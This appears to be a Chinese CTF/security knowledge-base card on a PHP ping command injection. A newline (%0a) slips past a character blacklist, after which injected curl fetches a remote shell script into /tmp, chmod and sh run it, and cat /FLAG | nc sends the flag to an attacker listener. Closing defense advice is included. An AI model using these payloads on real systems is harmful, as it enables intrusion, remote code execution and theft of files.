---
id: web-php-rce-ping-blacklist-newline-curl-staged-script-nc-exfil
title: ping 黑名单漏换行的命令注入：%0a 起新命令 + curl 落地 sh 脚本 + nc 外带 flag
type: scenario
domain: web
path: web/php/rce
technique: ping-command-injection-newline-staged-script-nc-exfil
aliases:
- 死亡ping命令
- ping 命令注入黑名单绕过
- '%0a 换行注入'
- curl 落地脚本
- 无 bash 反弹 shell
- nc 带外读 flag
- n1book web-command
tags:
- php
- rce
- command-injection
- ping
- newline
- blacklist-bypass
- ctf
- curl
- netcat
- exfiltration
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V758
  verified_at: '2026-11-14T13:55:42+08:00'
  notes: '已对照原文与5张截图核对：POST /ping.php 参数 ip=127.0.0.1%0a... 黑名单（$ { } ` ; & | ( ) " '' ~ ! @ # % ^ * [ ] \ : - _，漏换行）与原文一致；截图逐条对应 %0als、%0acurl 192.168.10.3/1.sh > /tmp/1.sh、%0achmod 777 /tmp/1.sh、%0ash /tmp/1.sh 均 200 OK，攻击机 nc 监听收到 n1book{6fa82809179d7f19c67259aa285a7729}（rcvd 40 字节）；环境 nginx 1.16.1 + PHP 7.3.18。修正：原文 nc 监听端只收到 flag（40 字节），ls 输出不走 nc 管道，原卡『收到 ls 输出与 FLAG』已改正；验证命令 %0aid 改为原文截图 %0als。原文无显式受影响版本，未设 affected_versions。dedup new：与 web-php-rce-ping-ip-regex-no-end-anchor-newline-short-command（12 字符长度限制+短命令）同为 ping 换行入口但触发条件与整条链（curl/chmod/sh/nc 分阶段外带）不同，非同一链，不合并。未验证点：未复跑。'
---

## 一句话结论

ping 测试点把输入拼进 shell 命令，黑名单过滤了 `$ { } \` ; & | ( ) " ' ~ ! @ # % ^ * [ ] \ : - _` 等大量元字符却漏掉换行符时，可用 `%0a` 在合法 IP 后另起一条命令；当容器内没有 bash/python、`sh` 无法用 `/dev/tcp` 反弹 shell 时，改为注入 `curl` 把远程 `1.sh` 下载到 `/tmp`、`chmod 777`、`sh` 执行，脚本内用 `cat /FLAG | nc <监听IP> <端口>` 把 flag 带出。

## 原理

- **换行等价于命令分隔符**：shell 解析脚本时把 `\n` 与 `;` 一样视为命令结束；黑名单若逐字符过滤 `;`、`&`、`|`、反引号等却不含 `\n`（及 URL 编码 `%0a`/`%0d`），拼接点依然可注入多条命令。
- **为什么分阶段**：「死亡 ping」容器只有 `sh`（通常 busybox），没有 bash，`bash -i >& /dev/tcp/...` 因程序不存在直接失败；`sh` 也不支持 `/dev/tcp` 伪设备。因此先在目标上落地一个脚本，再用解释器执行，payload 不受单条注入长度和特殊字符的限制。
- **落地与执行**：`curl <url> > /tmp/1.sh` 写文件；`chmod 777 /tmp/1.sh` 补执行位；`sh /tmp/1.sh` 执行。脚本里可以写任意多行命令（`ls`、`cat /FLAG | nc ...`），不受原黑名单逐字符过滤影响——黑名单只作用于注入点本身，管不到落地后的脚本内容。
- **带外回显**：目标无回显或输出被过滤时，`nc`（busybox 常自带）把命令输出连到攻击机监听端口；`cat /FLAG | nc 192.168.10.3 8080` 即完成数据外带，无需反弹交互 shell。
- **为什么能绕过**：过滤列表很长容易给人「安全」的错觉，但漏掉一个分隔符就全盘失效；同时 `>`、`/`、`.`、字母数字未被过滤，足以构造下载/赋权/执行三步。

## 触发条件

- 存在 ping/网络诊断类命令拼接点（`system`/`exec`/`shell_exec`/`popen`），未使用 `escapeshellarg`/参数数组。
- 黑名单未覆盖换行符（`\n`、`%0a`、`%0d`），或换行未被上层 WAF 解码/拦截。
- 目标容器可出网到攻击机（HTTP 下载脚本、nc 回连），`/tmp` 可写；镜像内有 `curl`/`wget` 与 `nc`/`sh`（busybox 即可）。
- 注入点有回显不是必需：整条链的外带结果由 `nc` 监听端观察。

## 利用步骤

1. 对 ping 参数做 fuzz，摸清黑名单：作者测出被拦字符为 `$ { } \` ; & | ( ) " ' ~ ! @ # % ^ * [ ] \ : - _`，而换行、`>`、`/`、`.` 可用。
2. 用 `%0a` 在合法 IP 后追加命令，先验证执行：

```text
127.0.0.1%0als    # 原文第一张截图即 %0als，响应 IP Ping 成功
```

3. 在攻击机准备 `1.sh`（内容按需），并起 Web 服务与 nc 监听：

```sh
# 1.sh
ls
cat /FLAG | nc 192.168.10.3 8080
```

4. 注入下载、赋权、执行三步：

```text
127.0.0.1%0acurl 192.168.10.3/1.sh > /tmp/1.sh
127.0.0.1%0achmod 777 /tmp/1.sh
127.0.0.1%0ash /tmp/1.sh
```

5. 攻击机 `nc -l 8080` 收到 `/FLAG` 内容（原文截图 rcvd 40 字节，即 flag；`ls` 输出走命令 stdout/HTTP 响应，不经过 nc 管道）。

## PoC

原文请求体（docker `web-command` 靶场，ping 功能参数）：

```text
# 黑名单：$ { } ` ; & | ( ) " ' ~ ! @ # % ^ * [ ] \ : - _
127.0.0.1%0acurl 192.168.10.3/1.sh > /tmp/1.sh
127.0.0.1%0achmod 777 /tmp/1.sh
127.0.0.1%0ash /tmp/1.sh
```

```sh
# 攻击机 1.sh
ls
cat /FLAG | nc 192.168.10.3 8080

# 攻击机监听
nc -l 8080
```

原文回显与 flag：`n1book{6fa82809179d7f19c67259aa285a7729}`（实验环境值）。

## 变体与关联

- **纯换行短命令注入**：若还有长度限制，可参考 [[web-php-rce-ping-ip-regex-no-end-anchor-newline-short-command]]（`1.1.1.1\nid` 5 字节内）。
- **分号/管道直接注入**：黑名单漏掉 `;`/`|` 时无需换行，见 [[web-php-rce-icpas-ping-ip-exec-command-injection]]。
- **下载落地 + 反弹**：白名单允许 `&` 与斜杠时用 `wget` 落地脚本再 bash 反弹，见 [[web-generic-command-injection-amp-decimal-ip-wget-reverse-shell]]。
- **无回显替代外带**：无 `nc` 时可用 `ping $(命令输出|base64)` 走 DNS 外带，见 [[ctf-web-noecho-ping-base64-dns-exfil]]。
- **文件读取替代**：`cat` 被过滤时用 `tac/head/tail/od` 等替代命令，见 [[web-php-rce-alternate-file-read-commands-error-oracle]]。

## 检测与防御

- 不拼接 shell：用参数数组（PHP 不可用时至少 `escapeshellarg`）或以 IP 库严格校验（`filter_var($ip, FILTER_VALIDATE_IP)` 且整串匹配、带 `^...$` 锚定）。
- 黑名单不可作为唯一防线：换行、Tab、`${IFS}`、编码变形极易遗漏；优先白名单与类型校验。
- 禁用不必要的高危函数（`system`/`exec`/`shell_exec`/`popen`），Web 进程降权运行。
- 限制容器出站：仅允许必要域名/IP，阻断 Web 进程访问内网管理网段与任意端口，降低脚本下载与 nc 外带的可行性。
- 监控 Web 进程异常子进程（ping 之外的 curl/wget/chmod/sh）、`/tmp` 新增可执行脚本与非常规出站连接；审计 80/443 以外的容器出站流量。
